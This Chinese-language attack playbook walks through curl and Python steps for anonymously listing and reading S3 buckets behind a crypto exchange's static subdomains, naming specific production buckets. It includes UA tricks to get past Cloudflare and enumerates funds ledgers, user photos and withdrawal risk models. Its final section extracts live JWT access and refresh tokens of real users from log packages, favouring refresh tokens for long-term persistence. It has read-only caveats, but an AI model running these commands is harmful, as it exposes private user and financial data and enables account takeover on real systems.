# S3 桶匿名 ListBucket + GetObject（static 子域前置 → 存储层直连）
# 适用：交易所/业务站的 static.<domain> 指向 S3（或 CF 前置的 S3）。
# 全部为只读 GET，禁止 PUT/DELETE，禁止批量下载用户数据。

B=http://static.<domain>          # 或 https
SRC=https://<bucket>.s3.<region>.amazonaws.com

# ---------- 0. 前置：换掉会被拦的 UA ----------
UA='curl/7.81.0'                  # python-urllib / 空 UA 常被 CF 前置 403

# ---------- 1. 顶层：拿桶名 + 前缀地图 ----------
curl -s -A "$UA" "$B/?list-type=2&delimiter=%2F&max-keys=1000"
# 判据：HTTP 200 且 body 含 <ListBucketResult><Name>BUCKET</Name><KeyCount>N</KeyCount>
#        + <CommonPrefixes><Prefix>xxx/</Prefix>...
# 注意：若只回 SPA 首页 HTML（无 ListBucketResult）→ 只是静态回落，不是真列举。

# ---------- 2. 直连区域端点，确认暴露在存储层（绕开前置） ----------
curl -s -A "$UA" "$SRC/?list-type=2&max-keys=3"
# 200 + ListBucketResult ⇒ 匿名 ListBucket 成立
# 301 PermanentRedirect ⇒ region 不对，读 <Endpoint> 换 region 重试
# 403 AccessDenied ⇒ 只禁 ListBucket，转第 4 步单键探测

# ---------- 3. 枚举用户上传/业务导出前缀 ----------
for p in '1%2Fuser%2Fcommon%2F' 'excel%2F' 'pdf%2F' 'app%2F'; do
  echo "== $p"; curl -s -A "$UA" "$B/?list-type=2&prefix=$p&max-keys=1000" | grep -oE '<Key>[^<]+' | sed 's/<Key>//' | head
done
# <IsTruncated>true</IsTruncated> 时继续：
#   &continuation-token=<NextContinuationToken>（做 URL 编码）

# ---------- 4. 单对象匿名读取（先 Range 取证 64 字节，不要整包拉） ----------
curl -s -A "$UA" -r 0-63 -D - -o /dev/null \
  "$B/1/user/common/<uuid>-<ts>.jpg"
# 判据：206 / Content-Type: image/jpeg / Content-Length: 原始尺寸
#       二进制头为 JPEG/PNG 魔数 ⇒ 原始用户文件可匿名下载

# ---------- 5. 取证落盘（仅元数据与少量样本） ----------
curl -s -A "$UA" "$B/?list-type=2&prefix=excel%2F&max-keys=1000" -o list_excel.xml
grep -c '<Key>' list_excel.xml

# ---------- 结论口径 ----------
# ListBucket 200 + GetObject 206  ⇒ 匿名可列举且可下载（本条）
# ListBucket 403 + GetObject 404/200 ⇒ 仅对象级匿名可读，需知道键名
# ListBucket 200 但只有 SPA 首页 ⇒ 假阳性
# 与 WAF 的关系：登记子域（kyc.*）被地域/ASN 规则挡死时，
#   同一批用户文件常在同一存储桶的另一个未受保护子域（static.*）下可读 —— 必查。

# ================= 6. 资金运营台账（prefix=excel/） =================
# 前提：第 1/2 步已完成，匿名 List+Get 成立。
curl -s -A "$UA" "$B/?list-type=2&prefix=excel%2F&max-keys=1000" -o list_excel.xml
grep -oE '<Key>[^<]+' list_excel.xml | sed 's/<Key>//'
# 观察口径（实测样本 44 键，9.4–15.9KB，44/44 HEAD 200）：
#   maker_userFund*.xlsx        做市账户余额（样本 89 行 / 88 条 usdt，2,000,000–20,000,000/户，合计 1,110,000,000）
#   maker_userFund(12)-*.xlsx   同族大盘（样本 72 行，合计 4,016,120,400）
#   spot_userFund*.xlsx         现货账户余额
#   量化账户充值*.xlsx          量化账户充值明细（样本 49×2,000,000=98,000,000 USDT）
#   节点退款*.xlsx              节点退款名单（样本 285 行，112 条 usdt 合计 101,250.16，备注「节点退款<uid>」）
#   模版_*划转账户base.xlsx     内部划转账户（样本 22 条，USDT 合计 33,000,000）

# 单表静态解析（不执行、不宏、不上传）：
python3 - <<'PY'
import zipfile, re
f = "maker_userFund-<ts>.xlsx"
z = zipfile.ZipFile(f)
print(z.namelist())
ss = z.read("xl/sharedStrings.xml").decode("utf-8", "ignore")
print(re.findall(r"<t[^>]*>([^<]*)</t>", ss)[:50])   # 列名/备注
print(z.read("xl/worksheets/sheet1.xml")[:2000])      # 行与数值
PY
# 判据：能列出「用户ID / 币种 / 数量」并算出分币种合计 ⇒ 资金台账泄露成立。

# ================= 7. 提现审批风控模型（prefix=machine-learning-model/WITHDRAW/） =================
curl -s -A "$UA" "$B/?list-type=2&prefix=machine-learning-model%2FWITHDRAW%2F&max-keys=1000" -o list_ml.xml
grep -c '<Key>' list_ml.xml     # 实测 719 份，间隔 4h，单份约 260KB，总量约 231.9MB
grep -oE '<Key>[^<]+' list_ml.xml | tail -3

# 取单份做静态指纹（严禁反序列化 / 严禁 ObjectInputStream 加载）：
curl -s -A "$UA" "$B/machine-learning-model/WITHDRAW/WITHDRAW-<ts>.serializable" -o wd.serializable
python3 - <<'PY'
d = open("wd.serializable","rb").read()
print(d[:4].hex())                                # aced0005 = Java 序列化流
import re
strs = re.findall(rb"[ -~]{4,}", d)
for k in (b"smile", b"RandomForest", b"approval_amount", b"GINI", b"CART"):
    print(k, any(k in s for s in strs))
print([s for s in strs if b"approval" in s or b"report_" in s][:20])
PY
# 判据：aced0005 + smile.classification.RandomForest + 特征
#   approval_amount / approval_amountUsd / approval_currencyId / report_00000001..37（实测 17 特征，GINI/CART）
#   ⇒ 提现审批风控模型的输入与决策边界可离线还原。
# 注意：拿到模型不等于能绕过——真绕开需真实账户与提现动作实测，非预期时不要执行资金操作。

# ================= 8. 管理面收尾对照（只读） =================
for q in acl policy location versioning; do
  printf "%s " "$q"; curl -s -o /dev/null -w '%{http_code}\n' -A "$UA" "$B/?$q"
done
# 实测均 403 AccessDenied ⇒ 匿名仅 List/Get；不要尝试 PUT 写探测。

# ================= 9. 同一站点通常不止一个桶：把所有 static 子域都列一遍 =================
# 实测形态：主 static 子域 → 桶 A（noahex-prod-public）；另一条静态子域
# （材料记作 staticontrol…channel.<domain>）→ 桶 B（bitradex-prod-public）。
# 两桶都匿名开放，且桶 B 更敏感：多出 admin/ app/ log/ bonus/ user/ 等内部前缀。
# 区分是不是两个桶，只看响应里的 <Name>：
for h in static.<domain> staticontrolchannel.<domain> staticontrol channel.<domain> static3.<domain>; do
  printf '== %s  ' "$h"
  curl -s -A "$UA" --max-time 8 "https://$h/?list-type=2&delimiter=%2F&max-keys=1000" \
    | tr -d '\n' | grep -oE '<Name>[^<]+</Name>|<KeyCount>[0-9]+' | head -2
  echo
done
# 判据：不同子域回不同 <Name> ⇒ 两个独立桶，各自 ACL 要分别验。
# 第二桶常因「运营图省事」把内部导出和客户端日志一起挂在公开读策略下。
# 阴性对照（必须有）：第三个 static 子域同参数应回 403 AccessDenied ——
#   证明开放面是桶配置，而不是「所有 static 子域都挂 S3 且全公开」。
#   实测：static3.<domain>/?list-type=2 → 403 AccessDenied。

# 桶 B 的高价值前缀（实测，仅列举 + 少量对象取证）：
#   admin/                    657 键 / 176,618,548B：605 个运营导出 xlsx
#                             （「合伙人去除单账号」「未首投」「新客未首投」「push 全量 14 天」等分群名单）
#                             + 52 个 txt（admin/email-content/_<ms>.txt 邮件文案）
#   app/                     19,528 键 / 82.3GB：其中 app/user/rpt/*.zip 11,963 个 = 用户客户端日志包
#                             （日志里明文落 Authorization: Bearer … 与 refreshToken，见第 12 节）
#   1/user/                  24,470 键 / 6.86GB：jpg 15,915 + png 8,534，用户上传实拍图（持续写入）
#   machine-learning-model/   2,705 键 / 4.8GB 提现风控模型快照
#   bonus/airdrop            空投名单
# 只读红线：不要批量下载用户图或日志包。

# ================= 10. 全量规模量化（逐页 continuation-token，只列不取） =================
python3 - <<'PY'
import urllib.request, urllib.parse, xml.etree.ElementTree as ET, collections
NS = '{http://s3.amazonaws.com/doc/2006-03-01/}'
UA = {'User-Agent': 'curl/7.81.0'}
BASE = 'https://static.<domain>'          # 或直连 https://<bucket>.s3.<region>.amazonaws.com

def walk(base, prefix):
    n = b = 0; ext = collections.Counter(); tok = None
    while True:
        u = f"{base}/?list-type=2&prefix={urllib.parse.quote(prefix, safe='')}&max-keys=1000"
        if tok:
            u += '&continuation-token=' + urllib.parse.quote(tok, safe='')
        r = ET.fromstring(urllib.request.urlopen(
            urllib.request.Request(u, headers=UA), timeout=20).read())
        for c in r.findall(NS + 'Contents'):
            k = c.find(NS + 'Key').text
            n += 1; b += int(c.find(NS + 'Size').text)
            ext['.' + k.rsplit('.', 1)[-1].lower() if '.' in k else ''] += 1
        t = r.find(NS + 'IsTruncated')
        if t is None or t.text != 'true':
            break
        tok = r.find(NS + 'NextContinuationToken').text
    return n, b, ext

for pre in ('1/user/', 'app/', 'admin/', 'excel/', 'machine-learning-model/'):
    print(pre, *walk(BASE, pre))
PY
# 口径：IsTruncated=false 才算翻完；只打印 n/bytes/扩展名分布，不落 Key 清单。
# 凭据面横向排查（键名层，秒级）：
#   全量 Key grep -Ei '\.(env|json|sql|pem|db|bak|yml)$|secret|token'
#   实测两桶键名层无 .env/.json/.sql/.pem/DB 导出 ⇒ 无凭据类对象，价值在数据面与日志包。

# ================= 11. 常见失败与边界 =================
# · 403 AccessDenied + "bucket acl" 文案   → 该桶 List 私有，转单键 GetObject 探测
# · 200 但 body 是 SPA 首页 HTML           → 静态托管回落，不是真列举（假阳性）
# · 301 PermanentRedirect                  → region 写错，读 <Endpoint> 换 region
# · CF 403 / 1010                          → UA 规则，换普通 curl UA；必要时直连 <bucket>.s3.<region>.amazonaws.com
# · 桶名猜错                               → 先解析子域 CNAME 看目标主机名，再按主机名打 ?list-type=2
# 只读红线：不做 PUT/DELETE/ACL 写探测；?acl/?policy/?location/?versioning 预期 403。

# ================= 12. app/user/rpt 客户端日志包内的明文会话凭据（credential-exposure） =================
# 这是本条最值钱的一段：桶可读只是入口，真正造成账户接管面的是包内落盘的登录响应。
# 前提：第 1/2/3 步已确认 app/user/rpt/ 匿名可列；只抽 1–2 个包即可，禁止批量下载。
UA='curl/7.81.0'
SRC=https://bitradex-prod-public.s3.ap-northeast-1.amazonaws.com

# 12.1 列举日志包：文件名 = <YYYYMMDD>_<HHMMSS>_<8hex>.zip，时间戳即上传时间
curl -s -A "$UA" "$SRC/?list-type=2&prefix=app%2Fuser%2Frpt%2F&max-keys=1000" -o list_rpt.xml
grep -oE '<Key>[^<]+' list_rpt.xml | sed 's/<Key>//' | head -3
# 实测翻页累计 11,962 个 zip，覆盖 2025-12-15 ~ 2026-11-09（293 天），
# 首 app/user/rpt/20251215_142839_bab59447.zip、末 app/user/rpt/20261109_180927_3aaddf7a.zip
# 翻页：IsTruncated=true 时带 &continuation-token=<NextContinuationToken>（或 &start-after=<lastKey>）

# 12.2 抽 1–2 个包（单包数 MB，别批量）
curl -s -A "$UA" -o s1.zip "$SRC/app/user/rpt/20261109_172719_5729b465.zip"   # 实测 4,744,025B
curl -s -A "$UA" -o s2.zip "$SRC/app/user/rpt/20261109_112039_0e6dc774.zip"   # 实测 4,527,028B
unzip -o s1.zip -d x1 && unzip -o s2.zip -d x2
ls x1   # 形如 "2026-11-09@<DEVICE-UUID>.log"（客户端按天分文件）

# 12.3 抽 JWT（完整三段式才要，避免截断串）
grep -ohE 'eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}' x1/*.log x2/*.log | sort -u > jwt.txt
wc -l jwt.txt

# 12.4 解 payload 看归属与有效期（不验签，只为判活跃度/归属）
python3 - <<'PY'
import base64, json
for t in open('jwt.txt').read().split():
    p = t.split('.')[1]; p += '=' * (-len(p) % 4)
    d = json.loads(base64.urlsafe_b64decode(p))
    print(d.get('scope'), d.get('sub'), d.get('accountId'), d.get('userId'), d.get('exp'))
PY
# 实测（2 个包）：10 个唯一 JWT = scope=auth ×5 + scope=refresh ×5
#   跨 2 个 deviceId、共 4 个不同用户账户
#   payload 含 "sub":"<真实邮箱>"、"accountId":7577…、"userId"/"userCode"、"exp" 最晚 ≈1796814899(2026-12-09)
#   同行还明文含 email / nickName / uid / lastLoginIp（登录响应原样落盘）
# 价值分级：
#   accessToken(scope=auth)  → 直接重放读 PII/余额，见条目 bitradex-app-accesstoken-replay-getgooglesecret-totp-seed-2f
#   refreshToken(scope=refresh) → 有效期更长，可续签出新 accessToken，泄露窗口更大（优先挑它做长期驻留）
# 判据（成立）：匿名 ListBucket 200 + zip 解出完整 JWT 且 payload 有真实 sub/accountId/exp；
#   仅解出截断串/占位符（xxxx、JWT 示例）不算。

# 12.5 同桶表格面：admin/ 运营导出与日志内 uid 可直接拼接成用户画像
curl -s -A "$UA" "$SRC/?list-type=2&prefix=admin%2F&max-keys=1000" | grep -c '<Key>'
# 实测 657 键；样例 admin/1-1784028094528.xlsx（14,535 行 uid）、
#            admin/3.10-4.10未首投-1775890132493.xlsx（19,099 行 uid）
# 解析仍用 zipfile 读 sharedStrings.xml / sheet1.xml，不执行、不宏、不上传。

# 12.6 等价入口与边界
# · CF 前置静态子域同参数 → 200 同一个 <Name>（两条入口，封一条不奏效），务必两边都验
# · 只读 GET；不 PUT/DELETE；不批量拉日志包（总量 82GB）与用户图
# · 凭据活性未复放时不写「已验证可登录」；且不向不在授权资产库的后端发请求（越界纪律）
# · 失败常见原因：CF 前置 403（换普通浏览器/curl UA）、包内只有 UI 日志不含登录响应（换时间更近的包）、
#   token 已过 exp（看 payload exp，挑最新的包）
